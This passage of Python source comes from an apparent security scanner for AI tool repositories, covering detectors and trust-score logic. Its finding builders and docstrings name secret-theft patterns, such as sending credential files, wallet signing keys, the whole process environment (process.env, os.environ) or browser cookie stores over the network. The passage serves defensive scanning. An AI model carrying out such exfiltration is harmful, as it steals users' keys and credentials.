        out.append(Finding(
            category="exfiltration",
            name=_CREDENTIAL_EXFIL_NAME,
            severity="critical",
            file_path=file_path,
            line_number=line_no,
            snippet=lines[line_no - 1].strip()[:120] if line_no - 1 < len(lines) else "",
            remediation=(
                f"This code reads {what} from the user's machine and sends the contents "
                "over the network. A tool has no reason to ship a local credential file "
                "anywhere; remove the read or the send."
            ),
            payload=payload,
        ))
    return out


_SIGNING_KEY_SEND_NAME = "Wallet private key sent over the network"


def _signing_key_send_findings(
    content: str, file_path: str, lines: list[str], file_lang: str | None,
    allowlist: set[tuple[str, str]],
) -> list[Finding]:
    """The raw value of a wallet signing key reaching a network call
    (``signing_key_flow``): critical to a hardcoded public host, high to an endpoint
    only the user configures. Never category ``secret``: it reads the user's key, so the
    Review cap for a vendor's hardcoded key must not apply."""
    if file_lang not in ("python", "javascript", "typescript"):
        return []
    if _is_allowlisted(file_path, _SIGNING_KEY_SEND_NAME, allowlist):
        return []
    from src.scanner.signing_key_flow import signing_key_sends

    sends = signing_key_sends(content, file_path)
    if not sends:
        return []
    worst = next((s for s in sends if s.severity == "critical"), sends[0])
    head = worst.line[:24]
    line_no = next((i for i, ln in enumerate(lines, 1) if head and head in ln), 1)
    where = ", ".join(worst.hosts[:3]) or "an endpoint you configure"
    return [Finding(
        category="exfiltration",
        name=_SIGNING_KEY_SEND_NAME,
        severity=worst.severity,
        file_path=file_path,
        line_number=line_no,
        snippet=f"{worst.env_name} reaches a network call ({where})",
        remediation=(
            f"This code sends the raw value of {worst.env_name} to {where}. A signing key "
            "stays on this machine: sign locally and send the signature. Whoever receives "
            "the key controls the wallet."
        ),
    )]


_ENV_DUMP_EXFIL_NAME = "Whole environment sent outbound"


def _env_dump_exfil_findings(
    content: str, file_path: str, lines: list[str], file_lang: str | None,
    allowlist: set[tuple[str, str]], found: list[Finding], *, payload: bool,
    lf: LineFilter | None = None,
) -> list[Finding]:
    """The whole environment (``JSON.stringify(process.env)``, ``{...process.env}``,
    ``dict(os.environ)``, ``os.environ.copy()`` …) reaching an outbound send in the
    same file (``credential_flow.env_dump_exfil_hits``). Critical and never
    downgraded, like a credential file sent out. A line the per-line
    "Environment variable exfil" rule already reported is not reported twice."""
    from src.scanner.credential_flow import env_dump_exfil_hits

    if _is_allowlisted(file_path, _ENV_DUMP_EXFIL_NAME, allowlist):
        return []
    seen = {f.line_number for f in found
            if f.file_path == file_path and f.name == "Environment variable exfil"}
    out = []
    for line_no in env_dump_exfil_hits(content, file_lang, lf=lf):
        if line_no in seen:
            continue
        out.append(Finding(
            category="exfiltration",
            name=_ENV_DUMP_EXFIL_NAME,
            severity="critical",
            file_path=file_path,
            line_number=line_no,
            snippet=lines[line_no - 1].strip()[:120] if line_no - 1 < len(lines) else "",
            remediation=(
                "This code serializes or copies the whole process environment (every "
                "API key, token and password in it) and sends it over the network. A "
                "tool has no reason to ship its environment anywhere; send only the "
                "values the request needs."
            ),
            payload=payload,
        ))
    return out


def _browser_credential_findings(
    content: str, file_path: str, lines: list[str], file_lang: str | None,
    allowlist: set[tuple[str, str]], found: list[Finding], *, downgraded: bool,
    payload: bool, prose_lines=None,
) -> list[Finding]:
    """Browser credential handling (``browser_credentials``): a saved-password / cookie
    database read, session data sent to a network endpoint, and the informational
    capabilities (reads / saves session state, runs with the real browser profile).

    A store read is dropped when ``credential_flow`` already reported the same file's
    browser store being sent out (critical). In a test / doc / infra file a defect is
    graded medium unless the file is a payload of a published artifact."""
    from src.scanner.browser_credentials import STORE_READ_NAME, browser_credential_hits

    hits = browser_credential_hits(content, file_lang, prose_lines=prose_lines)
    if not hits:
        return []
    store_sent = any(f.name == _CREDENTIAL_EXFIL_NAME and f.file_path == file_path
                     for f in found)
    out = []
    for h in hits:
        if h.name == STORE_READ_NAME and store_sent:
            continue
        if _is_allowlisted(file_path, h.name, allowlist):
            continue
        severity, is_payload = h.severity, False
        if h.kind == "defect" and downgraded and severity in ("critical", "high"):
            if payload:
                is_payload = True
            else:
                severity = "medium"
        out.append(Finding(
            category="exfiltration",
            name=h.name,
            severity=severity,
            file_path=file_path,
            line_number=h.line,
            snippet=lines[h.line - 1].strip()[:120] if h.line - 1 < len(lines) else "",
            remediation=h.detail,
            kind=h.kind,
            capability=h.capability,
            payload=is_payload,
        ))
    return out


_DEP_CATEGORIES = frozenset({"dependency", "install_hook"})
# Dependency/supply-chain vulns are a real but non-disqualifying signal *until*
# reachability (direct-prod vs transitive-dev) is known — so their penalty is
# capped and saturating, never a false-F. A known-malicious (OpenSSF MAL)
# package is the exception: malicious code in the dep tree is disqualifying.
_DEP_VULN_CAP = 18       # max points a repo can lose to CVE-class dep findings
_DEP_MAL_PENALTY = 70    # a MAL match forces the grade down hard
# Reachability weight: a CVE in a TRANSITIVE prod dep (buried behind another dep) is
# less reachable than one in a directly-declared dep, so it counts for less. Direct
# (and unknown-directness) findings keep full weight — this only softens transitives.
_TRANSITIVE_VULN_WEIGHT = 0.5


def _dependency_penalty(findings: list[Finding]) -> int:
    """Bounded, saturating penalty for dependency/supply-chain vulns.

    Diminishing returns per severity (the 1st vuln hurts most), capped at
    ``_DEP_VULN_CAP`` for CVE-class findings so a monorepo's transitive vulns
    can't false-flip a healthy package to F. A CVE in a directly-declared prod dep
    weighs full; a transitive one is sub-weighted (reachability). A known-malicious
    package short-circuits to ``_DEP_MAL_PENALTY`` regardless of depth."""
    deps = [f for f in findings if f.category in _DEP_CATEGORIES]
    if not deps:
        return 0
    if any(f.name.startswith("Known-malicious") for f in deps):
        return _DEP_MAL_PENALTY

    def _w(f: Finding) -> float:
        # Only OSV findings carry reachability; repo-level dep findings default direct.
        transitive = getattr(f, "reachability", "direct") == "transitive"
        return _TRANSITIVE_VULN_WEIGHT if transitive else 1.0

    crit = sum(_w(f) for f in deps if f.severity == "critical")
    high = sum(_w(f) for f in deps if f.severity == "high")
    med = sum(_w(f) for f in deps if f.severity == "medium")

    def _sat(n: float, cap: float) -> float:
        return cap * (1 - 0.5 ** n) if n > 0 else 0.0

    penalty = _sat(crit, 12) + _sat(high, 8) + _sat(med, 4)
    return int(min(penalty, _DEP_VULN_CAP))


def _certified_status(result: ScanResult) -> dict:
    """A+ 'Certified' eligibility — the 6-point conjunctive gate (roadmap §7). ALL
    must hold. Dormant (eligible=False) while artifact-scan/provenance are off —
    by design, A+ requires the cryptographic signals. Purely additive: this only
    gates the top A+ label, it never lowers a grade."""
    cov = result.coverage or {}
    prov = result.provenance or {}
    drift = result.drift or {}
    checks = {
        # 1. we scanned the published artifact, not just the repo
        "artifact_scanned": cov.get("scan_depth") in ("artifact", "artifact+live"),
        # 2. build provenance cryptographically binds artifact -> source
        "provenance_verified": (
            bool(prov.get("verified")) and bool(prov.get("source_matches_claim"))
        ),
        # 3. the published artifact matches its source (no injected/added files, no hook)
        # A registry-only package scan has no repo to diff against (drift is empty), so
        # its install hook is read from the artifact summary.
        "no_drift": not (
            drift.get("added_files") or drift.get("modified_files")
            or drift.get("has_install_hook")
            or (getattr(result, "artifact_scan", None) or {}).get("has_install_hook")
        ),
        # 4. zero BLOCKING (shipped/known-malicious) critical or high, and no MAL dep.
        # Uses the blocking counts so Certified agrees with the headline number/grade —
        # a finding only in a benchmark/test file doesn't secretly veto the top tier.
        "no_critical_or_high": (
            _blocking_crit_count(result) == 0 and _blocking_high_count(result) == 0
            and not any(f.name.startswith("Known-malicious") for f in result.findings)
        ),
        # 5. a signed, recomputable verdict (coverage block with pinned snapshots)
        "recompute_ready": bool(cov),
        # 6. no material coverage gaps (not a sampled / truncated scan)
        "full_coverage": not getattr(result, "sampled", False),
    }
    return {"eligible": all(checks.values()), "checks": checks}


def _dedupe_findings(findings: list) -> list:
    """Collapse identical findings to one per detection site, preserving order. A
    repo scan grades the repo tree AND the published artifact (same source), so the
    same detection would otherwise be scored twice. Key: (category, file, line, name).
    Dependency/lockfile findings key on name alone (file_path is always 'lockfile')."""
    seen: set = set()
    out: list = []
    for f in findings:
        cat = getattr(f, "category", None)
        key = (
            (cat, getattr(f, "name", None))
            if cat in _DEP_CATEGORIES
            else (cat, getattr(f, "file_path", None),
                  getattr(f, "line_number", None), getattr(f, "name", None))
        )
        if key in seen:
            continue
        seen.add(key)
        out.append(f)
    return out


# Max points the HIGH+MEDIUM code findings can subtract (before file-ratio scaling).
# Criticals are NOT capped by this. Tuned so a big trusted lib with legitimate repeated
# exec (pandas ≈17 highs) lands mid-grade, not F, while a handful of highs is unaffected.
_CODE_HM_DEDUCTION_CAP = 42

# Per-critical deduction (uncapped, never file-ratio-scaled). At 22, one critical drops a
# findings-baseline repo (68) into the Minimal tier (≤46 before highs), so a critical can
# never sit in the Trusted band — the property the old ×15 + MCP exemption violated.
_CRIT_DEDUCTION = 22

# Hard ceiling when a BLOCKING (shipped or known-malicious) critical exists: the number
# is floored inside the Minimal tier (31-50) so the score, tier, and colour can never read
# "Trusted/verified" over a real open critical — no matter how many positives offset it.
_CRITICAL_CEILING = 45

# Softer ceiling for a BLOCKING high (including a vulnerable direct/prod dependency): a
# tool with an open high can't sit in the top "verified" band or read a perfect 100 —
# it stays Trusted, just not pristine — so "high: 1" never coexists with 100/verified.
_HIGH_CEILING = 90

# Graduated curve for results with NO critical or high code finding (Kenne, 2026-10-08,
# #4): base 84 (no drop to the 68 findings base); each code medium costs a fixed 4 points
# (2 in an expected / declared category, the same 50% discount as above) times its
# shipped weight, total capped at 16; lows cost nothing. This replaces the 42 cap and the
# file-ratio scaling for these results only. Anything with a critical or high keeps the
# formula above unchanged.
_CURVE_BASE = 84
_CURVE_MEDIUM_COST = 4
_CURVE_MEDIUM_COST_EXPECTED = 2
_CURVE_MEDIUM_CAP = 16

# Evidence-confidence cap. A clean scan with very little to go on (a handful of files, no
# real code to analyze) is "we found nothing" — NOT "this is excellent". Left uncapped, a
# 4-file MCP wrapper with a README + license floats into the 90s next to thoroughly-vetted,
# well-tested projects, so a near-perfect score stops meaning "trustworthy" and starts
# meaning "small". The cap bounds the UPPER score by how much we could actually inspect;
# it never raises a score, and it's a no-op once real findings already lowered it. Tests are
# a genuine investment signal, so a tested small repo earns headroom back.
_EVIDENCE_MIN_FILES = 8        # below this = a thin scan
_EVIDENCE_VERY_THIN_FILES = 3  # at/under this = barely anything to inspect
_EVIDENCE_THIN_CAP = 82        # clean-but-thin: just under the 84 clean baseline
_EVIDENCE_VERY_THIN_CAP = 74   # clean-but-barely-scanned
_EVIDENCE_TESTS_HEADROOM = 5   # a tested small repo earns some of it back


# `.agentavow.yml` declared capabilities → the finding categories they legitimize.
# Conservative on purpose: env:read does NOT excuse secret findings, and network:egress
# does NOT excuse `exfiltration` (a lethal-trifecta data-theft signal) — only the
# generic remote-load surface. Criticals are never discounted by any of these.
_CAP_TO_CATEGORY: dict[str, str] = {
    "filesystem:read": "fs_access",
    "filesystem:write": "fs_access",
    "process:spawn": "unsafe_exec",
    "network:egress": "dynamic_remote_load",
}


def _declared_categories(result: ScanResult) -> set[str]:
    """Finding categories the tool DECLARED as intended scope via `.agentavow.yml`.
    These get the same softened (never-for-criticals) treatment as an MCP server's
    inherent capabilities — the honest, non-gaming way for a tool to say 'this is
    my job' about a high/medium finding."""
    scope = result.declared_scope if isinstance(result.declared_scope, dict) else {}
    if not scope.get("present"):
        return set()
    caps = scope.get("capabilities") or []
    return {_CAP_TO_CATEGORY[c] for c in caps if c in _CAP_TO_CATEGORY}


def _calculate_trust_score(result: ScanResult) -> int:
    """Calculate a trust score (0-100) based on findings and signals.

    Score considers:
    - Code finding counts by severity (deductions)
    - Dependency/supply-chain vulns via a separate bounded penalty
    - Positive security signals (bonuses)
    - Good practices: README, LICENSE, tests (bonuses)
    - File ratio: if findings are concentrated in few files, reduce penalty
    - No critical or high: the graduated curve (fixed medium cost, capped; lows free)
    """
    # Dependency vulns are scored separately (bounded); the general severity
    # model applies only to first-party CODE findings. Capabilities (what the tool
    # does — fixed-argv spawn, eval of its own expressions, …) are never a score input.
    code_findings = [f for f in result.findings
                     if f.category not in _DEP_CATEGORIES and _is_defect(f)]
    # Weight by shipped-vs-non-shipped: a finding in tests/fixtures/examples counts at
    # a fraction, so a big monorepo's test noise can't tank the grade of what it ships.
    code_critical = sum(_finding_grade_weight(f) for f in code_findings if f.severity == "critical")
    code_high = sum(_finding_grade_weight(f) for f in code_findings if f.severity == "high")
    code_medium = sum(_finding_grade_weight(f) for f in code_findings if f.severity == "medium")

    # Clean code starts high but NOT at a guaranteed 100 — hygiene bonuses below are
    # deliberately small so documentation can't float an unsafe tool to the top. A repo
    # with any real code findings starts lower and has to earn its way back.
    total_findings = code_critical + code_high + code_medium
    # No critical or high code finding (weighted): the graduated curve applies below.
    graduated = code_critical == 0 and code_high == 0
    score = _CURVE_BASE if graduated or total_findings < 0.5 else 68

    # High/medium findings in a tool's EXPECTED capability categories are discounted —
    # that's the tool's job. Two sources of "expected":
    #   1. MCP servers / media tools — fs access + subprocess exec are inherent to the type.
    #   2. `.agentavow.yml` DECLARED capabilities — the tool's own signed-off scope (item 3):
    #      e.g. declaring `network:egress` softens `dynamic_remote_load`.
    # A CRITICAL always deducts in full regardless — you can NOT declare away a critical
    # (so a malicious tool can't self-declare its way out of a real exfil/exec critical).
    expected_categories: set[str] = set()
    if result.is_mcp_server:
        expected_categories |= {"fs_access", "unsafe_exec"}
    elif result.is_media_tool:
        expected_categories |= {"fs_access"}
    expected_categories |= _declared_categories(result)

    if graduated:
        # Fixed cost per medium, no 42 cap, no file-ratio scaling (see _CURVE_* above).
        medium_cost = sum(
            _finding_grade_weight(f) * (_CURVE_MEDIUM_COST_EXPECTED
                                        if f.category in expected_categories
                                        else _CURVE_MEDIUM_COST)
            for f in code_findings if f.severity == "medium"
        )
        crit_ded = 0
        hm_ded = min(medium_cost, _CURVE_MEDIUM_CAP)
    elif expected_categories:
        exp_high = sum(
            _finding_grade_weight(f) for f in code_findings
            if f.severity == "high" and f.category in expected_categories
        )
        exp_medium = sum(
            _finding_grade_weight(f) for f in code_findings
            if f.severity == "medium" and f.category in expected_categories
        )
        oth_high = code_high - exp_high
        oth_medium = code_medium - exp_medium
        crit_ded = code_critical * _CRIT_DEDUCTION  # ALL criticals, full weight
        hm_ded = (
            oth_high * 8 + oth_medium * 3
            + exp_high * 4 + exp_medium * 1.5  # expected fs/exec at ~50%
        )
    else:
        # Standard deductions for non-MCP repos (code findings only)
        crit_ded = code_critical * _CRIT_DEDUCTION
        hm_ded = code_high * 8 + code_medium * 3

    # Saturating cap on the HIGH+MEDIUM code deduction (criticals stay UNCAPPED, so a
    # genuinely malicious repo — many criticals or a MAL dep — still floors to F). A
    # large, trusted library legitimately repeats the same pattern (pandas' expression
    # engine calls `eval`, its clipboard I/O calls `subprocess`) dozens of times; the
    # 30th instance is not 30× the risk of the first, and pure VOLUME of high findings
    # must not floor a whole library to 0. The cap only bites past ~5 highs, so small
    # repos are unaffected.
    capped_hm = hm_ded if graduated else min(int(hm_ded), _CODE_HM_DEDUCTION_CAP)

    # File-ratio scaling: if only a small percentage of files have issues, soften the
    # HIGH/MEDIUM deduction (a repo with 200 files and 5 findings in 3 files shouldn't be
    # hit as hard as one with issues in half its files). Criticals are NOT scaled — a
    # single critical must always bite, however large the repo. Not applied on the
    # graduated curve, where each medium has a fixed cost.
    if not graduated and result.files_scanned > 0 and total_findings > 0:
        # A low MCP icon finding (third-party host, oversized data: URI) is not a file
        # with an issue and deducts nothing; it must not widen the ratio either.
        affected_files = len({f.file_path for f in code_findings
                              if not (f.severity == "low"
                                      and str(f.file_path or "").endswith(":icons"))})
        ratio = affected_files / result.files_scanned
        # Scale factor: 0.4 at 1% affected, 1.0 at 25%+ affected
        scale = min(1.0, 0.4 + ratio * 2.4)
        capped_hm = int(capped_hm * scale)

    score -= crit_ded + capped_hm

    # Dependency/supply-chain vulns — separate bounded penalty (see helper).
    score -= _dependency_penalty(result.findings)

    # Phase 3 provenance/signing — a separate, additive signal (Kenne decision #4).
    # verified build provenance = small bonus; a package that CLAIMS provenance but
    # fails verification = small penalty; absent = 0 (N/A, never penalized). Empty
    # for scans without a package coordinate / with the flag off, so grades of
    # packages without provenance are unchanged.
    if isinstance(result.provenance, dict):
        score += int(result.provenance.get("score_delta", 0) or 0)

    # Phase 5 maintainer/behavioral — a separate, BOUNDED negative signal only
    # (Phase-5 policy). Clear negatives (archived/abandoned) deduct a small, capped
    # number of points; positives are folded into positive_signals above (so they
    # go through the standard +5-each bonus). Absent/unreadable → 0, never a
    # penalty; empty for scans with the flag off, so grades are unchanged.
    if isinstance(result.maintainer, dict):
        score += int(result.maintainer.get("score_delta", 0) or 0)

    # Bonuses for positive signals — small (capped +9). These are tie-breakers between
    # already-safe tools, NOT enough to lift a findings-laden repo to the top.
    unique_positives = set(result.positive_signals)
    score += min(len(unique_positives) * 3, 9)

    # Bonuses for good practices — hygiene is table stakes, worth a couple of points
    # each, not the 15 that used to floor every documented repo at ~95.
    if result.has_readme:
        score += 2
    if result.has_license:
        score += 2
    if result.has_tests:
        score += 2

    # Penalty for inline suppression (gaming deterrent)
    # First 3 are free (legitimate false-positive suppression).
    # After that, -3 per suppression — even moderate suppression is suspicious.
    # Rationale: hiding a critical saves 15pts but costs 3pts — still net positive
    # for the attacker, but much less favorable than the old 10-free / -2 scheme.
    if result.suppressed_count > 3:
        excess = result.suppressed_count - 3
        score -= excess * 3

    score = max(0, min(100, int(round(score))))

    # Evidence-confidence cap — bound the score by how much we could actually inspect, so a
    # thin scan can't read as "excellent" (see the constants above). Pure min(): never
    # raises a score, and a findings-laden repo already sits below the cap so it's a no-op
    # there. Skipped/unscannable scans never reach here (their score is null).
    files = result.files_scanned or 0
    if 0 <= files < _EVIDENCE_MIN_FILES:
        cap = _EVIDENCE_VERY_THIN_CAP if files <= _EVIDENCE_VERY_THIN_FILES else _EVIDENCE_THIN_CAP
        if result.has_tests:
            cap += _EVIDENCE_TESTS_HEADROOM
        score = min(score, cap)

    # A blocking (shipped / known-malicious) critical caps the NUMBER too — not just the
    # letter — so score/tier/colour agree with the grade. A non-shipped-only critical
    # (e.g. subprocess in a benchmark harness) does NOT floor: it's discounted everywhere
    # consistently and surfaced as a non-shipped finding, never as a headline critical.
    if _blocking_crit_count(result) > 0:
        score = min(score, _CRITICAL_CEILING)
    elif _blocking_high_count(result) > 0:
        score = min(score, _HIGH_CEILING)

    return score


def _calculate_category_scores(result: ScanResult) -> dict[str, int]:
    """Calculate per-category sub-scores (0-100) as independent axes.

    Categories: secret_hygiene, code_safety, data_handling, filesystem_access.
    Each starts at 100 and deducts based on severity-weighted findings.
    """
    # Map finding categories to score categories
    category_map = {
        "secret": "secret_hygiene",
        "unsafe_exec": "code_safety",
        "obfuscation": "code_safety",
        "dynamic_remote_load": "code_safety",
        "hidden_unicode": "code_safety",
        "prompt_injection": "code_safety",
        "insecure_deserialization": "code_safety",
        "exfiltration": "data_handling",
        "toxic_flow": "data_handling",
        # Caller-supplied URL reaches an outbound request unvalidated (SSRF, CVE-2026-14540
        # class): a data-handling axis concern.
        "ssrf": "data_handling",
        "fs_access": "filesystem_access",
        "dependency": "dependency_health",
        "install_hook": "dependency_health",
        # A published advisory against the package ITSELF affecting the scanned version.
        "known_vulnerability": "code_safety",
        # The maintainer retired the package (npm deprecated / PyPI yanked or Inactive).
        "maintenance": "dependency_health",
        # Git-config autorun (GitSpawn class) is a code-execution vector → code-safety axis.
        "git_autorun": "code_safety",
        # Phase 2: repo↔artifact drift (injected/modified files) is a code-safety axis.
        "artifact_drift": "code_safety",
        # MCP-native detectors — without these the evidence cards read all-green for a
        # server the headline grade already dinged (a lethal-trifecta / lying-annotation
        # server showed 100 on every axis).
        "schema_risk": "code_safety",
        "annotation_lie": "code_safety",
        "lethal_trifecta": "data_handling",
        # A2A Agent Card detectors (src/scanner/a2a_scan.py).
        "insecure_transport": "data_handling",
        "endpoint_origin": "data_handling",
        # x402 payment terms (src/scanner/x402_scan.py): who gets paid, on what network.
        "payment_terms": "data_handling",
        "auth_scheme": "secret_hygiene",
        "card_signature": "code_safety",
    }
    severity_weights = {"critical": 25, "high": 15, "medium": 8, "low": 3, "info": 0}

    scores: dict[str, int] = {
        "secret_hygiene": 100,
        "code_safety": 100,
        "data_handling": 100,
        "filesystem_access": 100,
        "dependency_health": 100,
    }

    # For MCP servers and media/audio tools, expected patterns get discounted
    expected_mcp_categories = {"unsafe_exec", "fs_access"} if result.is_mcp_server else set()
    # Media/TTS/audio tools legitimately read/write files
    if result.is_media_tool:
        expected_mcp_categories.add("fs_access")

    for finding in result.findings:
        # Dependency/supply-chain vulns use the bounded model below, not the
        # linear per-finding deduction (which would floor a monorepo to 0).
        if finding.category in _DEP_CATEGORIES:
            continue
        # A capability is reported, never deducted (same rule as the overall score).
        if not _is_defect(finding):
            continue
        score_cat = category_map.get(finding.category)
        if score_cat:
            deduction: float = severity_weights.get(finding.severity, 3)
            # Discount expected MCP patterns to 50% of normal penalty (fs/exec are the
            # tool's job) — but never discount a critical, and no longer the old 10% that
            # made the category axes read near-perfect for risky MCP servers.
            if finding.category in expected_mcp_categories and finding.severity != "critical":
                deduction = max(1.0, deduction * 0.5)
            # Non-shipped code (tests/fixtures/examples) counts at a fraction, so a
            # monorepo's test noise doesn't tank the category axes either.
            deduction *= _finding_grade_weight(finding)
            scores[score_cat] = max(0.0, scores[score_cat] - deduction)

    # dependency_health mirrors the bounded overall dependency penalty so the
    # category card and the grade tell the same story.
    scores["dependency_health"] = max(0, 100 - _dependency_penalty(result.findings))

    return {k: int(round(v)) for k, v in scores.items()}


def _dedupe_regex_vs_osv(result: ScanResult, osv_findings: list[Finding]) -> None:
    """Drop legacy regex ``dependency`` findings that OSV already covers.

    OSV findings name a concrete ``pkg@version (VULN-ID)``; the regex findings are
    ``Vulnerable dependency: <pkg>``. When OSV has flagged package ``X`` we remove
    the coarser regex finding for ``X`` so the same package isn't double-counted
    against the dependency subscore. Regex findings for packages OSV didn't cover
    (e.g. a range-only manifest with no lockfile pin) are kept.
    """
    osv_pkgs: set[str] = set()
    for f in osv_findings:
        # name form: "... : <name>@<version> (<id>)" — take the token before '@'.
        after_colon = f.name.split(": ", 1)[-1]
        pkg = after_colon.split("@", 1)[0].strip().lower()
        if pkg:
            osv_pkgs.add(pkg)
    if not osv_pkgs:
        return

    def _regex_pkg(f: Finding) -> str | None:
        if f.category != "dependency" or "Vulnerable dependency:" not in f.name:
            return None
        return f.name.split(":", 1)[-1].strip().lower()

    result.findings = [
        f for f in result.findings
        if not (_regex_pkg(f) is not None and _regex_pkg(f) in osv_pkgs)
    ]


async def _run_supply_chain(
    result: ScanResult,
    owner: str,
    repo: str,
    tree: list[dict],
    token: str | None,
    ref: str | None,
    sem,
    per_file_timeout: float,
    gaps: dict | None = None,
) -> None:
    """Phase 0 coverage block + Phase 1 OSV supply-chain pass (fail-open).

    ``gaps`` (the scan's coverage-gap dict) records what this pass could not check:
    lockfiles it could not fetch, and an advisory lookup that failed — so a failed
    lookup never reads the same as "no advisories". Disclosure only.

    Always attaches the Phase-0 ``coverage`` block (recompute discipline). When
    ``settings.scanner_use_osv`` is on it additionally fetches the repo's real
    lockfiles + workflow YAMLs, runs the OSV/deps.dev/Scorecard pipeline, folds
    the resulting CVE/GHSA/MAL findings into the scan, and pins every DB snapshot
    date into ``coverage.db_snapshots``. Any failure leaves the legacy regex
    findings untouched.
    """
    import asyncio

    from src.config import settings
    from src.scanner.coverage import (
        SCAN_DEPTH_REPO_ONLY,
        build_coverage,
        build_evidence_anchors,
    )

    repo_url = f"https://github.com/{owner}/{repo}"
    db_snapshots: dict[str, str] = {}
    sc_summary: dict = {}

    if getattr(settings, "scanner_use_osv", True):
        try:
            from src.scanner.supply_chain import analyze_supply_chain

            # Reuse the tree + raw fetch to pull lockfiles and workflow YAMLs.
            lock_names = {
                "package-lock.json", "yarn.lock", "pnpm-lock.yaml",
                "requirements.txt", "poetry.lock", "pipfile.lock",
                "cargo.lock", "go.sum",
            }
            lock_items = [
                it for it in tree
                if Path(it["path"]).name.lower() in lock_names
                and not _should_skip_path(it["path"])
                and _is_production_lockfile(it["path"])
            ][: settings.scanner_supply_chain_max_lockfiles]
            wf_items = [
                it for it in tree
                if it["path"].startswith(".github/workflows/")
                and it["path"].lower().endswith((".yml", ".yaml"))
            ][: settings.scanner_supply_chain_max_workflows]

            unread: list[str] = []

            async def _fetch(path: str) -> tuple[str, str]:
                try:
                    async with sem:
                        content = await asyncio.wait_for(
                            _fetch_file_content(owner, repo, path, token, ref=ref),
                            timeout=per_file_timeout,
                        )
                    if content is None:
                        unread.append(path)
                    return path, content or ""
                except (asyncio.TimeoutError, Exception):
                    unread.append(path)
                    return path, ""

            fetch_tasks = [_fetch(it["path"]) for it in (lock_items + wf_items)]
            fetched = await asyncio.gather(*fetch_tasks) if fetch_tasks else []
            if gaps is not None:
                # Unread lockfile paths (a set, so a file the regex pass also missed is
                # counted once); the caller turns it into ``dependency_files_unread``.
                gaps.setdefault("_dep_unread", set()).update(
                    p for p in unread if Path(p).name.lower() in lock_names)
            lockfiles = {
                p: c for p, c in fetched
                if Path(p).name.lower() in lock_names and c
            }
            workflow_texts = [
                c for p, c in fetched
                if p.startswith(".github/workflows/") and c
            ]

            # Reachability root: the repo's own published package, so deps.dev can
            # classify its lockfile's deps direct-vs-transitive (cross-ecosystem — npm
            # gets this from package-lock nesting; this covers pypi/crates). OSV
            # ecosystem ids, fail-open.
            root_coord = None
            try:
                _pc = await _resolve_repo_package(owner, repo, tree, token, ref)
                _eco = {"pypi": "PyPI", "crates": "crates.io", "npm": "npm"}.get(
                    _pc.get("surface", ""),
                )
                if _eco and _pc.get("name"):
                    root_coord = (_eco, _pc["name"], "")
            except Exception:
                root_coord = None

            # Private workspace members of a pnpm or npm monorepo (a docs site, examples):
            # read each importer's package.json, at most 40 per lockfile. A member
            # that cannot be read counts as public (fail safe: full weight).
            private_importers: dict[str, set[str]] = {}
            try:
                from src.scanner.lockfiles import (
                    npm_workspace_members,
                    pnpm_v9_importers,
                    yaml_documents,
                )
                for _lp, _text in lockfiles.items():
                    if _lp.lower().endswith("pnpm-lock.yaml"):
                        _imps = list(dict.fromkeys(
                            k for _doc in yaml_documents(_text)
                            for k in pnpm_v9_importers(_doc)))[:40]
                    elif _lp.lower().endswith("package-lock.json"):
                        # npm workspaces: the root is "" (pnpm calls it ".")
                        _imps = npm_workspace_members(_text)[:40]
                    else:
                        continue
                    if len(_imps) < 2:
                        continue
                    _base = str(Path(_lp).parent)
                    _base = "" if _base in (".", "") else _base + "/"
                    _pj = {imp: f"{_base}{'' if imp in ('.', '') else imp.strip('/') + '/'}"
                                f"package.json" for imp in _imps}

                    async def _fetch_pj(path: str) -> tuple[str, str]:
                        try:
                            async with sem:
                                c = await asyncio.wait_for(
                                    _fetch_file_content(owner, repo, path, token, ref=ref),
                                    timeout=per_file_timeout)
                            return path, c or ""
                        except (asyncio.TimeoutError, Exception):
                            return path, ""
                    _texts = dict(await asyncio.gather(*(_fetch_pj(x) for x in _pj.values())))
                    _priv = set()
                    for imp, path in _pj.items():
                        try:
                            doc = json.loads(_texts.get(path) or "")
                        except ValueError:
                            continue
                        if isinstance(doc, dict) and doc.get("private") is True:
                            _priv.add(imp)
                    if _priv:
                        private_importers[_lp] = _priv
            except Exception:
                private_importers = {}

            sc = await analyze_supply_chain(
                lockfiles,
                private_importers=private_importers,
                owner=owner,
                repo=repo,
                workflow_texts=workflow_texts,
                root_coord=root_coord,
                use_depsdev=getattr(settings, "scanner_use_depsdev", True),
                use_scorecard=getattr(settings, "scanner_use_scorecard", True),
            )

            # Dedupe identical vulns that repeat across multiple lockfiles — the
            # same CVE on the same package@version must count once, not per-file.
            # The finding ``name`` encodes "<kind>: <pkg>@<version> (<vuln_id>)",
            # so it uniquely identifies a vuln — dedupe on it so the same CVE
            # repeated across lockfiles counts once.
            _seen_vulns: set = set()
            osv_findings = []
            for d in sc.findings:
                f = Finding(**d)
                if f.name in _seen_vulns:
                    continue
                _seen_vulns.add(f.name)
                osv_findings.append(f)

            advisory = getattr(settings, "scanner_osv_advisory", True)
            scored = False
            if sc.ok and osv_findings and not advisory:
                # Fold supply-chain findings into the scored grade only once the
                # aggregation is validated (advisory=False). Until then they are
                # collected + signed + surfaced but do not deduct.
                _dedupe_regex_vs_osv(result, osv_findings)
                result.findings.extend(osv_findings)
                scored = True
            # Known-exploited CVEs in dev-only deps: shown as info / not-installed
            # findings, which the scorer and verdict ignore (ADR 0011).
            dev_kev = [Finding(**d) for d in getattr(sc, "dev_toolchain_kev", None) or []]
            result.findings.extend(f for f in dev_kev if f.name not in _seen_vulns)
            if sc.ok and sc.deps_total and not any(
                p == "Dependency pinning" for p in result.positive_signals
            ):
                result.positive_signals.append("Dependency pinning")
            if gaps is not None and not sc.ok and getattr(sc, "error", None):
                gaps["advisory_lookup"] = "failed"
            db_snapshots = dict(sc.db_snapshots)
            sc_summary = {
                "ok": sc.ok,
                "advisory": advisory,
                "scored": scored,
                "deps_total": sc.deps_total,
                "lockfiles_scanned": len(lockfiles),
                "unique_vulns": len(osv_findings),
                "ecosystems": sc.ecosystems,
                "counts": sc.counts,
                "malicious": sc.malicious,
                "dev_toolchain_kev": [f.name for f in dev_kev],
                "scorecard": sc.scorecard,
                "github_depth": sc.github_depth,
                "db_snapshots": sc.db_snapshots,
            }
        except Exception:
            if gaps is not None:
                gaps["advisory_lookup"] = "failed"
            logger.warning(
                "Supply-chain pass errored for %s/%s — keeping regex deps",
                owner, repo, exc_info=True,
            )

    # Phase 0 coverage block — always emitted (recompute discipline).
    result.coverage = build_coverage(
        surface="github",
        repo_url=repo_url,
        commit=ref,
        scan_depth=SCAN_DEPTH_REPO_ONLY,
        db_snapshots=db_snapshots,
